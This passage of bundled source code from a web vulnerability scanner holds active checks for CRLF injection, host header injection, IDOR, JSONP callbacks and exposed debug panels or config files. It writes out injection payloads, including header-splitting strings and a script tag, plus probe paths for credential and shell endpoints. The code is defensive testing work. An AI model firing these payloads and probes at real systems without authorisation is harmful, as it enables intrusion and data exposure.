    return continueWith({
      nextStep: "testOrigin",
      state: { ...state, originTests: remainingTests }
    });
  });
  return {
    metadata: {
      id: "cors-advanced",
      name: "Advanced CORS Misconfiguration",
      description: "Detects CORS misconfigurations including origin reflection, null origin, regex bypass, backtick bypass, backslash bypass, and credential impact analysis",
      type: "active",
      tags: [Tags.CORS],
      severities: [Severity.MEDIUM, Severity.INFO],
      aggressivity: {
        minRequests: 0,
        maxRequests: 9
      }
    },
    initState: () => ({
      originTests: [],
      requestHost: "",
      requestScheme: ""
    }),
    dedupeKey: keyStrategy().withHost().withPort().withPath().build()
  };
});

// packages/backend/src/checks/crlf-injection/index.ts
var INJECTED_HEADER_NAME = "X-Injected";
var INJECTED_HEADER_VALUE = "true";
var PAYLOADS3 = [
  "%0d%0aX-Injected: true",
  "%0aX-Injected: true",
  "\r\nX-Injected: true",
  "%0d%0a%0d%0a<script>alert(1)</script>",
  "%%0d0a%%0d0aX-Injected: true"
];
var crlf_injection_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        testParams,
        currentPayloadIndex: 0,
        currentParamIndex: 0
      }
    });
  });
  step("testPayloads", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    if (state.currentPayloadIndex >= PAYLOADS3.length) {
      const nextParamIndex = state.currentParamIndex + 1;
      if (nextParamIndex >= state.testParams.length) {
        return done({ state });
      }
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: nextParamIndex,
          currentPayloadIndex: 0
        }
      });
    }
    const currentPayload = PAYLOADS3[state.currentPayloadIndex];
    if (currentPayload === void 0) {
      return done({ state });
    }
    const testValue = currentParam.value + currentPayload;
    const testRequestSpec = currentParam.inject(testValue);
    const { request: testRequest, response: testResponse } = await context.sdk.requests.send(testRequestSpec);
    if (testResponse !== void 0) {
      const injectedHeader = testResponse.getHeader(
        INJECTED_HEADER_NAME.toLowerCase()
      )?.[0];
      if (injectedHeader !== void 0 && injectedHeader.trim() === INJECTED_HEADER_VALUE) {
        return done({
          findings: [
            {
              name: "CRLF Injection in parameter '" + currentParam.name + "'",
              description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to CRLF injection. The injected header \`X-Injected: true\` appeared in the response headers, confirming HTTP header injection.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

This can be escalated to HTTP response splitting, session fixation, or XSS via injected headers.`,
              severity: Severity.MEDIUM,
              correlation: {
                requestID: testRequest.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== void 0 && currentPayload.includes("<script>") && responseBody.includes("<script>alert(1)</script>")) {
        return done({
          findings: [
            {
              name: "CRLF Injection with Body Injection in parameter '" + currentParam.name + "'",
              description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to CRLF injection with HTTP response splitting. The injected content appeared in the response body.

**Payload used:**
\`\`\`
${testValue}
\`\`\``,
              severity: Severity.MEDIUM,
              correlation: {
                requestID: testRequest.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return continueWith({
      nextStep: "testPayloads",
      state: {
        ...state,
        currentPayloadIndex: state.currentPayloadIndex + 1
      }
    });
  });
  return {
    metadata: {
      id: "crlf-injection",
      name: "CRLF / HTTP Header Injection",
      description: "Detects CRLF injection by injecting line breaks and verifying header reflection in the response",
      type: "active",
      tags: [Tags.CRLF, Tags.INJECTION],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: PAYLOADS3.length
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentPayloadIndex: 0,
      currentParamIndex: 0
    }),
    when: (target) => {
      return hasParameters(target);
    }
  };
});

// packages/backend/src/checks/csrf-missing/index.ts
var CSRF_TOKEN_NAMES = [
  "csrf",
  "csrftoken",
  "csrf_token",
  "csrf-token",
  "_csrf",
  "_token",
  "token",
  "authenticity_token",
  "__requestverificationtoken",
  "csrfmiddlewaretoken",
  "nonce",
  "antiforgery",
  "__antiforgerytoken",
  "anti-forgery-token",
  "xsrf_token",
  "_xsrf"
];
function extractPostForms(html) {
  const forms = [];
  const formRegex = /<form[^>]*>[\s\S]*?<\/form>/gi;
  let match;
  while ((match = formRegex.exec(html)) !== null) {
    const formTag = match[0];
    const methodMatch = formTag.match(/method\s*=\s*["']?(\w+)["']?/i);
    const method = methodMatch?.[1]?.toUpperCase() ?? "GET";
    if (method === "POST") {
      forms.push(formTag);
    }
  }
  return forms;
}
function hasCSRFToken(formHtml) {
  const hiddenInputs = formHtml.match(/<input[^>]*type\s*=\s*["']?hidden["']?[^>]*>/gi) ?? [];
  for (const input of hiddenInputs) {
    const nameMatch = input.match(/name\s*=\s*["']?([^"'\s>]+)["']?/i);
    if (nameMatch) {
      const name = nameMatch[1].toLowerCase();
      if (CSRF_TOKEN_NAMES.some((token) => name.includes(token))) {
        return true;
      }
    }
  }
  const metaMatch = /<meta[^>]*name\s*=\s*["']?csrf[^"'\s>]*["']?[^>]*>/i.test(formHtml);
  return metaMatch;
}
var csrf_missing_default = defineCheck(({ step }) => {
  step("checkForms", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const contentType = response.getHeader("content-type")?.[0]?.toLowerCase();
    if (contentType === void 0 || !contentType.includes("text/html")) {
      return done({ state });
    }
    const body = response.getBody()?.toText();
    if (body === void 0 || body.length === 0) {
      return done({ state });
    }
    if (!/<form/i.test(body)) {
      return done({ state });
    }
    const postForms = extractPostForms(body);
    if (postForms.length === 0) {
      return done({ state });
    }
    const findings = [];
    for (const form of postForms) {
      if (!hasCSRFToken(form)) {
        const actionMatch = form.match(/action\s*=\s*["']?([^"'\s>]+)["']?/i);
        const action = actionMatch?.[1] ?? "(same page)";
        findings.push({
          name: "POST Form Missing CSRF Token",
          description: `A form with \`method="POST"\` and action \`${action}\` does not contain a hidden CSRF token field. This may allow an attacker to craft a cross-site request that the server will accept as legitimate.

**Known CSRF token field names checked:**
${CSRF_TOKEN_NAMES.map((n) => `\`${n}\``).join(", ")}`,
          severity: Severity.MEDIUM,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "csrf-missing",
      name: "Missing CSRF Protection",
      description: "Detects HTML forms with method POST that lack a CSRF token hidden field",
      type: "passive",
      tags: [Tags.CSRF],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/debug-panel-discovery/index.ts
var PROBES = [
  { path: "/debug", severity: Severity.HIGH, indicators: ["debug", "traceback", "stack trace"], label: "Debug endpoint" },
  { path: "/debug/", severity: Severity.HIGH, indicators: ["debug", "traceback"], label: "Debug endpoint" },
  { path: "/_debug", severity: Severity.HIGH, indicators: ["debug", "profiler"], label: "Debug endpoint" },
  { path: "/__debug__/", severity: Severity.HIGH, indicators: ["django", "debug toolbar", "djdt"], label: "Django Debug Toolbar" },
  { path: "/elmah.axd", severity: Severity.HIGH, indicators: ["elmah", "error log"], label: "ELMAH error log" },
  { path: "/trace.axd", severity: Severity.HIGH, indicators: ["trace", "application trace"], label: "ASP.NET trace" },
  { path: "/admin", severity: Severity.MEDIUM, indicators: ["admin", "login", "dashboard", "panel"], label: "Admin panel" },
  { path: "/admin/", severity: Severity.MEDIUM, indicators: ["admin", "login", "dashboard", "panel"], label: "Admin panel" },
  { path: "/administrator", severity: Severity.MEDIUM, indicators: ["administrator", "login", "panel"], label: "Administrator panel" },
  { path: "/manage", severity: Severity.MEDIUM, indicators: ["manage", "dashboard"], label: "Management panel" },
  { path: "/management", severity: Severity.MEDIUM, indicators: ["management", "dashboard"], label: "Management panel" },
  { path: "/phpmyadmin", severity: Severity.HIGH, indicators: ["phpmyadmin", "pma_", "mysql"], label: "phpMyAdmin" },
  { path: "/pma", severity: Severity.HIGH, indicators: ["phpmyadmin", "pma_", "mysql"], label: "phpMyAdmin" },
  { path: "/adminer.php", severity: Severity.HIGH, indicators: ["adminer", "login", "sql"], label: "Adminer database tool" },
  { path: "/wp-admin/", severity: Severity.MEDIUM, indicators: ["wordpress", "wp-login", "wp-admin"], label: "WordPress admin" },
  { path: "/_profiler/", severity: Severity.HIGH, indicators: ["profiler", "symfony", "debug"], label: "Symfony profiler" },
  { path: "/api/debug", severity: Severity.HIGH, indicators: ["debug", "api", "trace"], label: "API debug endpoint" },
  { path: "/actuator", severity: Severity.HIGH, indicators: ["actuator", "health", "info", "beans"], label: "Spring Boot Actuator" },
  { path: "/actuator/env", severity: Severity.HIGH, indicators: ["propertySources", "systemProperties", "activeProfiles"], label: "Spring Actuator /env" },
  { path: "/actuator/health", severity: Severity.MEDIUM, indicators: ["status", "UP", "DOWN"], label: "Spring Actuator /health" },
  { path: "/graphiql", severity: Severity.MEDIUM, indicators: ["graphiql", "graphql", "query"], label: "GraphiQL IDE" },
  { path: "/altair", severity: Severity.MEDIUM, indicators: ["altair", "graphql"], label: "Altair GraphQL client" },
  { path: "/playground", severity: Severity.MEDIUM, indicators: ["playground", "graphql"], label: "GraphQL Playground" },
  { path: "/console", severity: Severity.HIGH, indicators: ["console", "repl", "interactive", "werkzeug"], label: "Interactive console" },
  { path: "/_console", severity: Severity.HIGH, indicators: ["console", "interactive", "werkzeug"], label: "Interactive console" },
  { path: "/shell", severity: Severity.HIGH, indicators: ["shell", "terminal", "command"], label: "Web shell" }
];
var debug_panel_discovery_default = defineCheck(({ step }) => {
  step("probeEndpoints", async (state, context) => {
    if (state.probes.length === 0) {
      return done({ state });
    }
    const [current, ...remaining] = state.probes;
    if (current === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setPath(current.path);
      spec.setMethod("GET");
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const statusCode = response.getCode();
        const body = response.getBody()?.toText()?.toLowerCase() ?? "";
        if (statusCode === 200 && body.length > 0) {
          const matched = current.indicators.some(
            (indicator) => body.includes(indicator.toLowerCase())
          );
          if (matched) {
            return done({
              findings: [
                {
                  name: `${current.label} Discovered at ${current.path}`,
                  description: `${current.label} is accessible at \`${current.path}\`.

This may expose sensitive application internals, debug information, or administrative functionality.`,
                  severity: current.severity,
                  correlation: {
                    requestID: request.getId(),
                    locations: []
                  }
                }
              ],
              state: { probes: remaining }
            });
          }
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "probeEndpoints",
      state: { probes: remaining }
    });
  });
  return {
    metadata: {
      id: "debug-panel-discovery",
      name: "Debug & Admin Panel Discovery",
      description: "Discovers exposed debug endpoints, admin panels, profilers, and interactive consoles",
      type: "active",
      tags: [Tags.DEBUG, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.MEDIUM, Severity.HIGH],
      aggressivity: {
        minRequests: 1,
        maxRequests: PROBES.length
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({
      probes: [...PROBES]
    })
  };
});

// packages/backend/src/checks/file-upload-extension/index.ts
var EXECUTABLE_EXTENSIONS = [
  ".php",
  ".php3",
  ".php5",
  ".phtml",
  ".asp",
  ".aspx",
  ".jsp",
  ".jspx",
  ".cgi",
  ".py",
  ".pl",
  ".sh",
  ".bat",
  ".exe",
  ".dll",
  ".com"
];
var XSS_EXTENSIONS = [".svg", ".html", ".htm", ".shtml"];
function extractFilenames(body) {
  const filenames = [];
  const regex = /filename\s*=\s*"?([^";\r\n]+)"?/gi;
  let match = regex.exec(body);
  while (match !== null) {
    if (match[1] !== void 0) {
      filenames.push(match[1].trim());
    }
    match = regex.exec(body);
  }
  return filenames;
}
function getExtension(filename) {
  const dotIndex = filename.lastIndexOf(".");
  if (dotIndex === -1) return "";
  return filename.substring(dotIndex).toLowerCase();
}
var file_upload_extension_default = defineCheck(({ step }) => {
  step("checkUpload", (state, context) => {
    const { request, response } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const contentType = request.getHeader("Content-Type")?.[0]?.toLowerCase();
    if (contentType === void 0 || !contentType.includes("multipart/form-data")) {
      return done({ state });
    }
    const statusCode = response.getCode();
    if (statusCode < 200 || statusCode >= 300) {
      return done({ state });
    }
    const body = request.getBody()?.toText();
    if (body === void 0) {
      return done({ state });
    }
    const filenames = extractFilenames(body);
    if (filenames.length === 0) {
      return done({ state });
    }
    for (const filename of filenames) {
      const ext = getExtension(filename);
      if (ext === "") continue;
      const isExecutable = EXECUTABLE_EXTENSIONS.includes(ext);
      const isXSSVector = XSS_EXTENSIONS.includes(ext);
      if (isExecutable) {
        return done({
          findings: [
            {
              name: `Dangerous File Upload Accepted: ${filename}`,
              description: `The server accepted an upload with executable extension \`${ext}\`.

**Filename:** \`${filename}\`

If the uploaded file is served from the web root, this may allow Remote Code Execution.`,
              severity: Severity.HIGH,
              correlation: {
                requestID: request.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
      if (isXSSVector) {
        return done({
          findings: [
            {
              name: `Potentially Dangerous File Upload Accepted: ${filename}`,
              description: `The server accepted an upload with extension \`${ext}\` that can be used for Cross-Site Scripting.

**Filename:** \`${filename}\``,
              severity: Severity.MEDIUM,
              correlation: {
                requestID: request.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "file-upload-extension",
      name: "Dangerous File Upload Extension",
      description: "Detects accepted uploads with executable or XSS-capable file extensions",
      type: "passive",
      tags: [Tags.FILE_UPLOAD, Tags.RCE],
      severities: [Severity.HIGH, Severity.MEDIUM],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: (target) => {
      const contentType = target.request.getHeader("Content-Type")?.[0]?.toLowerCase();
      return contentType !== void 0 && contentType.includes("multipart/form-data");
    }
  };
});

// packages/backend/src/checks/host-header-advanced/index.ts
var ATTACKER2 = "evil-scanner.invalid";
function createTests(originalHost) {
  return [
    {
      name: "host-replace",
      headerName: "Host",
      headerValue: ATTACKER2,
      description: "Replace Host header with attacker domain"
    },
    {
      name: "x-forwarded-host",
      headerName: "X-Forwarded-Host",
      headerValue: ATTACKER2,
      description: "X-Forwarded-Host override \u2014 trusted by many reverse-proxy setups"
    },
    {
      name: "x-host",
      headerName: "X-Host",
      headerValue: ATTACKER2,
      description: "X-Host header injection"
    },
    {
      name: "x-original-host",
      headerName: "X-Original-Host",
      headerValue: ATTACKER2,
      description: "X-Original-Host header used by some CDNs/proxies"
    },
    {
      name: "forwarded",
      headerName: "Forwarded",
      headerValue: `host=${ATTACKER2}`,
      description: "RFC 7239 Forwarded header with attacker host"
    },
    {
      name: "host-port-injection",
      headerName: "Host",
      headerValue: `${originalHost}:${ATTACKER2}`,
      description: "Port field injection in Host header"
    },
    {
      name: "host-crlf",
      headerName: "Host",
      headerValue: `${originalHost}\r
X-Injected: ${ATTACKER2}`,
      description: "CRLF injection in Host header value"
    },
    {
      name: "x-forwarded-for-host",
      headerName: "X-Forwarded-For",
      headerValue: ATTACKER2,
      description: "X-Forwarded-For with attacker domain (misuse as host)"
    }
  ];
}
var PASSWORD_RESET_INDICATORS = [
  "reset",
  "password",
  "forgot",
  "token",
  "confirm",
  "verify",
  "activate"
];
var host_header_advanced_default = defineCheck(({ step }) => {
  step("captureBaseline", (state, context) => {
    const { request, response } = context.target;
    const baselineBody = response?.getBody()?.toText() ?? "";
    const url = new URL(request.getUrl());
    const tests = createTests(url.hostname);
    return continueWith({
      nextStep: "testHeaders",
      state: { tests, baselineBody }
    });
  });
  step("testHeaders", async (state, context) => {
    if (state.tests.length === 0) {
      return done({ state });
    }
    const [currentTest, ...remainingTests] = state.tests;
    if (currentTest === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setHeader(currentTest.headerName, currentTest.headerValue);
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const responseBody = response.getBody()?.toText() ?? "";
        const bodyReflected = responseBody.includes(ATTACKER2);
        let headerReflected = false;
        const locationHeader = response.getHeader("location")?.[0];
        if (locationHeader?.includes(ATTACKER2)) {
          headerReflected = true;
        }
        if (bodyReflected || headerReflected) {
          const path = context.target.request.getPath().toLowerCase();
          const isPasswordResetContext = PASSWORD_RESET_INDICATORS.some(
            (indicator) => path.includes(indicator) || responseBody.toLowerCase().includes(indicator)
          );
          const severity = isPasswordResetContext ? Severity.HIGH : Severity.MEDIUM;
          const impactNote = isPasswordResetContext ? "\n\n\u26A0\uFE0F **High Impact:** This endpoint appears related to password reset / account verification. Host header injection here can poison reset links, sending victims to an attacker-controlled domain." : "";
          return done({
            findings: [
              {
                name: `Host Header Injection via ${currentTest.headerName}`,
                description: `The server reflects the injected host value in its response.

**Technique:** ${currentTest.description}
**Header:** \`${currentTest.headerName}: ${currentTest.headerValue}\`
**Reflected in:** ${bodyReflected ? "response body" : ""}${bodyReflected && headerReflected ? " and " : ""}${headerReflected ? "Location header" : ""}${impactNote}`,
                severity,
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state: { ...state, tests: remainingTests }
          });
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "testHeaders",
      state: { ...state, tests: remainingTests }
    });
  });
  return {
    metadata: {
      id: "host-header-advanced",
      name: "Advanced Host Header Injection",
      description: "Detects host header injection via Host, X-Forwarded-Host, X-Host, Forwarded, port injection, and CRLF, with password-reset poisoning impact analysis",
      type: "active",
      tags: [Tags.HOST_HEADER, Tags.INJECTION],
      severities: [Severity.HIGH, Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: 8
      }
    },
    initState: () => ({
      tests: [],
      baselineBody: ""
    }),
    dedupeKey: keyStrategy().withHost().withPort().withPath().build()
  };
});

// packages/backend/src/checks/htaccess-disclosure/index.ts
var PROBES2 = [
  {
    path: "/.htaccess",
    patterns: [/RewriteRule/i, /RewriteCond/i, /AuthType/i, /Deny from/i, /Order\s+(allow|deny)/i],
    label: ".htaccess configuration"
  },
  {
    path: "/.htpasswd",
    patterns: [/^[a-zA-Z0-9._-]+:\$[a-zA-Z0-9]+\$/m, /^[a-zA-Z0-9._-]+:\{[A-Z]+\}/m],
    label: ".htpasswd credentials"
  },
  {
    path: "/web.config",
    patterns: [/<configuration>/i, /<system\.web>/i, /<system\.webServer>/i],
    label: "IIS web.config"
  },
  {
    path: "/crossdomain.xml",
    patterns: [/<cross-domain-policy>/i],
    label: "Flash crossdomain.xml"
  },
  {
    path: "/clientaccesspolicy.xml",
    patterns: [/<access-policy>/i, /<cross-domain-access>/i],
    label: "Silverlight clientaccesspolicy.xml"
  },
  {
    path: "/WEB-INF/web.xml",
    patterns: [/<web-app/i, /<servlet/i],
    label: "Java WEB-INF/web.xml"
  },
  {
    path: "/META-INF/MANIFEST.MF",
    patterns: [/Manifest-Version/i, /Main-Class/i],
    label: "Java META-INF/MANIFEST.MF"
  }
];
var htaccess_disclosure_default = defineCheck(({ step }) => {
  step("probeFiles", async (state, context) => {
    if (state.probes.length === 0) {
      return done({ state });
    }
    const [current, ...remaining] = state.probes;
    if (current === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setPath(current.path);
      spec.setMethod("GET");
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const statusCode = response.getCode();
        const body = response.getBody()?.toText() ?? "";
        if (statusCode === 200 && body.length > 0) {
          const matched = current.patterns.some((pattern) => pattern.test(body));
          if (matched) {
            return done({
              findings: [
                {
                  name: `Exposed Configuration: ${current.label}`,
                  description: `The file at \`${current.path}\` is publicly accessible and contains configuration data.

This may expose sensitive server configuration, authentication credentials, or application internals.`,
                  severity: Severity.MEDIUM,
                  correlation: {
                    requestID: request.getId(),
                    locations: []
                  }
                }
              ],
              state: { probes: remaining }
            });
          }
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "probeFiles",
      state: { probes: remaining }
    });
  });
  return {
    metadata: {
      id: "htaccess-disclosure",
      name: "Configuration File Disclosure",
      description: "Detects exposed .htaccess, web.config, crossdomain.xml, and Java deployment descriptors",
      type: "active",
      tags: [Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: PROBES2.length
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({
      probes: [...PROBES2]
    })
  };
});

// packages/backend/src/checks/http-param-pollution/index.ts
var http_param_pollution_default = defineCheck(({ step }) => {
  step("baseline", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    const baselineBodyLength = context.target.response?.getBody()?.toText()?.length ?? 0;
    return continueWith({
      nextStep: "testParams",
      state: {
        ...state,
        testParams,
        currentParamIndex: 0,
        baselineBodyLength
      }
    });
  });
  step("testParams", async (state, context) => {
    if (state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const param = state.testParams[state.currentParamIndex];
    if (param === void 0) {
      return done({ state });
    }
    const spec = context.target.request.toSpec();
    const currentQuery = context.target.request.getQuery();
    const duplicateValue = param.value + "_hpp_test";
    const hppParam = `${encodeURIComponent(param.name)}=${encodeURIComponent(duplicateValue)}`;
    const newQuery = currentQuery ? currentQuery + "&" + hppParam : hppParam;
    spec.setQuery(newQuery);
    try {
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const responseBody = response.getBody()?.toText() ?? "";
        const responseLength = responseBody.length;
        const lengthDiff = Math.abs(responseLength - state.baselineBodyLength);
        const hasDuplicate = responseBody.includes(duplicateValue);
        if (hasDuplicate && lengthDiff > 10) {
          return done({
            findings: [
              {
                name: `HTTP Parameter Pollution in '${param.name}'`,
                description: `Parameter \`${param.name}\` in ${param.source} is susceptible to HTTP parameter pollution. Duplicating the parameter with value \`${duplicateValue}\` resulted in a different response (body length changed by ${lengthDiff} bytes), and the duplicate value appeared in the response.

Different server-side technologies handle duplicate parameters differently (first wins, last wins, concatenation), which can be exploited to bypass input validation or WAF rules.`,
                severity: Severity.LOW,
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state
          });
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "testParams",
      state: {
        ...state,
        currentParamIndex: state.currentParamIndex + 1
      }
    });
  });
  return {
    metadata: {
      id: "http-param-pollution",
      name: "HTTP Parameter Pollution",
      description: "Detects HTTP parameter pollution by duplicating query and body parameters and comparing responses",
      type: "active",
      tags: [Tags.PARAMETER_POLLUTION, Tags.INPUT_VALIDATION],
      severities: [Severity.LOW],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0,
      baselineBodyLength: 0
    }),
    when: (target) => hasParameters(target)
  };
});

// packages/backend/src/checks/idor-pattern/index.ts
var IDOR_PARAM_NAMES = [
  "id",
  "user_id",
  "userid",
  "uid",
  "account",
  "account_id",
  "accountid",
  "profile",
  "profile_id",
  "profileid",
  "order",
  "order_id",
  "orderid",
  "doc",
  "doc_id",
  "docid",
  "file",
  "file_id",
  "fileid",
  "record",
  "record_id",
  "recordid",
  "pid",
  "item",
  "item_id",
  "itemid"
];
function isNumeric(value) {
  return /^\d+$/.test(value);
}
function isIdorParam(name) {
  const lower = name.toLowerCase();
  return IDOR_PARAM_NAMES.some(
    (idorName) => lower === idorName || lower.endsWith("_" + idorName)
  );
}
var idor_pattern_default = defineCheck(({ step }) => {
  step("findIdParams", (state, context) => {
    const params = extractParameters2(context);
    const testParams = params.filter(
      (p) => isNumeric(p.value) && isIdorParam(p.name)
    );
    if (testParams.length === 0) {
      return done({ state });
    }
    const baselineBodyLength = context.target.response?.getBody()?.toText()?.length ?? 0;
    const baselineStatus = context.target.response?.getCode() ?? 200;
    return continueWith({
      nextStep: "testParams",
      state: {
        ...state,
        testParams,
        currentParamIndex: 0,
        baselineBodyLength,
        baselineStatus
      }
    });
  });
  step("testParams", async (state, context) => {
    if (state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const param = state.testParams[state.currentParamIndex];
    if (param === void 0) {
      return done({ state });
    }
    const originalValue = parseInt(param.value, 10);
    const testValues = [
      String(originalValue + 1),
      String(originalValue - 1)
    ];
    for (const testValue of testValues) {
      if (testValue === "0" || testValue === param.value) continue;
      const spec = param.inject(testValue);
      try {
        const { request, response } = await context.sdk.requests.send(spec);
        if (response !== void 0) {
          const status = response.getCode();
          const bodyLength3 = response.getBody()?.toText()?.length ?? 0;
          if (status === 200 && state.baselineStatus === 200 && bodyLength3 > 0 && Math.abs(bodyLength3 - state.baselineBodyLength) > 20) {
            return done({
              findings: [
                {
                  name: `Potential IDOR in parameter '${param.name}'`,
                  description: `Parameter \`${param.name}\` (value: \`${param.value}\`) in ${param.source} may be vulnerable to Insecure Direct Object Reference. Changing the value to \`${testValue}\` returned a 200 response with a different body length (${bodyLength3} vs ${state.baselineBodyLength} bytes), suggesting access to a different object.

Manual verification is required to confirm unauthorized access to another user's data.`,
                  severity: Severity.MEDIUM,
                  correlation: {
                    requestID: request.getId(),
                    locations: []
                  }
                }
              ],
              state
            });
          }
        }
      } catch {
      }
    }
    return continueWith({
      nextStep: "testParams",
      state: {
        ...state,
        currentParamIndex: state.currentParamIndex + 1
      }
    });
  });
  return {
    metadata: {
      id: "idor-pattern",
      name: "IDOR Pattern Detection",
      description: "Detects potential Insecure Direct Object References by incrementing/decrementing numeric ID parameters and comparing responses",
      type: "active",
      tags: [Tags.IDOR],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().withQueryKeys().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0,
      baselineBodyLength: 0,
      baselineStatus: 200
    }),
    when: (target) => hasParameters(target)
  };
});

// packages/backend/src/checks/jsonp-callback/index.ts
var CALLBACK_PARAM_NAMES = ["callback", "cb", "jsonp", "jsonpcallback", "func", "fn"];
var CANARY = "evil_callback_12345";
var jsonp_callback_default = defineCheck(({ step }) => {
  step("findCallbackParams", (state, context) => {
    const allParams = extractParameters2(context);
    const callbackParams = allParams.filter(
      (param) => CALLBACK_PARAM_NAMES.includes(param.name.toLowerCase())
    );
    if (callbackParams.length === 0) {
      const responseBody = context.target.response?.getBody()?.toText();
      if (responseBody !== void 0 && /\w+\s*\(/.test(responseBody)) {
        const queryParams = allParams.filter((p) => p.source === "query");
        if (queryParams.length > 0) {
          return continueWith({
            nextStep: "testCallback",
            state: { testParams: queryParams, currentParamIndex: 0 }
          });
        }
      }
      return done({ state });
    }
    return continueWith({
      nextStep: "testCallback",
      state: { testParams: callbackParams, currentParamIndex: 0 }
    });
  });
  step("testCallback", async (state, context) => {
    if (state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const param = state.testParams[state.currentParamIndex];
    if (param === void 0) {
      return done({ state });
    }
    try {
      const spec = param.inject(CANARY);
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const body = response.getBody()?.toText() ?? "";
        if (body.includes(CANARY + "(")) {
          return done({
            findings: [
              {
                name: `JSONP Callback Injection in parameter '${param.name}'`,
                description: `Parameter \`${param.name}\` controls a JSONP callback function name. An attacker can use this to exfiltrate data cross-origin.

**Payload used:**
\`\`\`
${CANARY}
\`\`\`

The response contained \`${CANARY}(\` confirming the callback is reflected.`,
                severity: Severity.MEDIUM,
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state
          });
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "testCallback",
      state: { ...state, currentParamIndex: state.currentParamIndex + 1 }
    });
  });
  return {
    metadata: {
      id: "jsonp-callback",
      name: "JSONP Callback Injection",
      description: "Detects JSONP endpoints that allow callback function name injection",
      type: "active",
      tags: [Tags.XSS, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0
    }),
    when: (target) => {
      const query = target.request.getQuery();
      return query !== void 0 && query !== "";
    }
  };
});

// packages/backend/src/checks/jwt-weak-signing/index.ts
var JWT_REGEX2 = /eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*/g;
function base64UrlDecode(str) {
  const padded = str.replace(/-/g, "+").replace(/_/g, "/");
  const padding = padded.length % 4;
  const withPadding = padding ? padded + "=".repeat(4 - padding) : padded;
  try {
    return atob(withPadding);
  } catch {
    return "";
  }
}
function parseJwtHeader(token) {
  const parts = token.split(".");
  if (parts.length < 2 || parts[0] === void 0) return void 0;
  const decoded = base64UrlDecode(parts[0]);
  if (!decoded) return void 0;
  try {
    return JSON.parse(decoded);
  } catch {
    return void 0;
  }
}
function parseJwtPayload(token) {
  const parts = token.split(".");
  if (parts.length < 2 || parts[1] === void 0) return void 0;
  const decoded = base64UrlDecode(parts[1]);
  if (!decoded) return void 0;
  try {
    return JSON.parse(decoded);
  } catch {
    return void 0;
  }
}
